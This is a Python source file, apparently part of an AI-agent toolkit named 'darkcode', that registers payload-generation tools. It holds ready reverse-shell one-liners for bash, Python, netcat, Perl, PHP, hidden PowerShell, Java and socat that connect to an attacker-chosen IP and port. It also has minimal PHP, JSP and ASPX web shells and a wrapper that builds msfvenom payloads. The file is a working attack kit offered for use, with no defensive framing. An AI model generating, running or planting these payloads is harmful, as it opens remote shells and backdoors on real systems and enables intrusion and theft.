from __future__ import annotations

from darkcode.tools.base import tool

REVERSE = {
    "bash": "bash -i >& /dev/tcp/{ip}/{port} 0>&1",
    "bash-tcp": "/bin/bash -c 'exec /bin/bash -i >& /dev/tcp/{ip}/{port} 0>&1'",
    "python": ("python3 -c 'import socket,subprocess,os;"
               "s=socket.socket();s.connect((\"{ip}\",{port}));"
               "os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);"
               "subprocess.call([\"/bin/sh\",\"-i\"])'"),
    "nc": "nc -e /bin/sh {ip} {port}",
    "nc-mkfifo": "rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {ip} {port} >/tmp/f",
    "perl": "perl -e 'use Socket;$i=\"{ip}\";$p={port};socket(S,PF_INET,SOCK_STREAM,"
            "getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i))))"
            "{open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");}'",
    "php": "php -r '$s=fsockopen(\"{ip}\",{port});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    "powershell": ("powershell -NoP -NonI -W Hidden -Exec Bypass -Command "
                   "\"$c=New-Object Net.Sockets.TCPClient('{ip}',{port});"
                   "$s=$c.GetStream();[byte[]]$b=0..65535|%{0};"
                   "while(($i=$s.Read($b,0,$b.Length)) -ne 0)"
                   "{$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);"
                   "$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';"
                   "$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);"
                   "$s.Flush()};$c.Close()\""),
    "java": ("Runtime r = Runtime.getRuntime(); Process p = r.exec("
             "new String[]{\"/bin/bash\",\"-c\",\"exec 5<>/dev/tcp/{ip}/{port};"
             "cat <&5 | while read line; do $line 2>&5 >&5; done\"});"
             "p.waitFor();"),
    "socat": "socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{ip}:{port}",
}

WEBSHELLS = {
    "php": "<?php system($_GET['c']); ?>",
    "php-mini": "<?={$_REQUEST['c']};?>",
    "jsp": ("<%@ page import=\"java.util.*,java.io.*\"%><% "
            "Process p=Runtime.getRuntime().exec(request.getParameter(\"c\"));"
            "BufferedReader br=new BufferedReader(new InputStreamReader(p.getInputStream()));"
            "String l;while((l=br.readLine())!=null){out.println(l);}%>"),
    "aspx": ("<%@ Page Language=\"C#\" %><% var p=System.Diagnostics.Process.Start("
             "new System.Diagnostics.ProcessStartInfo(\"cmd.exe\",\"/c \"+Request[\"c\"])); %>"),
}


@tool("reverse_shell", "Generate payload reverse shell.",
      {"type": "object", "properties": {
          "ip": {"type": "string"}, "port": {"type": "integer"},
          "kind": {"type": "string"}}, "required": ["ip", "port"]},
      category="payload")
async def reverse_shell(ip: str, port: int = 4444, kind: str = "all") -> str:
    if kind != "all":
        template = REVERSE.get(kind)
        if not template:
            return f"ERROR: jenis {kind}. Tersedia: {', '.join(REVERSE)}"
        return f"[{kind}]\n{template.format(ip=ip, port=port)}"
    return "\n\n".join(f"[{k}]\n{v.format(ip=ip, port=port)}" for k, v in REVERSE.items())


@tool("webshell", "Snippet webshell minimal.",
      {"type": "object", "properties": {"kind": {"type": "string"}}},
      category="payload")
async def webshell(kind: str = "all") -> str:
    if kind != "all":
        return WEBSHELLS.get(kind, f"ERROR: {', '.join(WEBSHELLS)}")
    return "\n\n".join(f"[{k}]\n{v}" for k, v in WEBSHELLS.items())


@tool("msfvenom", "Wrapper msfvenom bila terpasang.",
      {"type": "object", "properties": {
          "payload": {"type": "string"}, "lhost": {"type": "string"},
          "lport": {"type": "integer"}, "format": {"type": "string"}},
       "required": ["payload", "lhost", "lport"]}, category="payload")
async def msfvenom(payload: str, lhost: str, lport: int, format: str = "elf") -> str:
    import asyncio
    import shutil
    if not shutil.which("msfvenom"):
        return "msfvenom tidak terpasang"
    proc = await asyncio.create_subprocess_exec(
        "msfvenom", "-p", payload, f"LHOST={lhost}", f"LPORT={lport}",
        "-f", format, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.STDOUT)
    out, _ = await proc.communicate()
    return out.decode(errors="replace")[:20000]       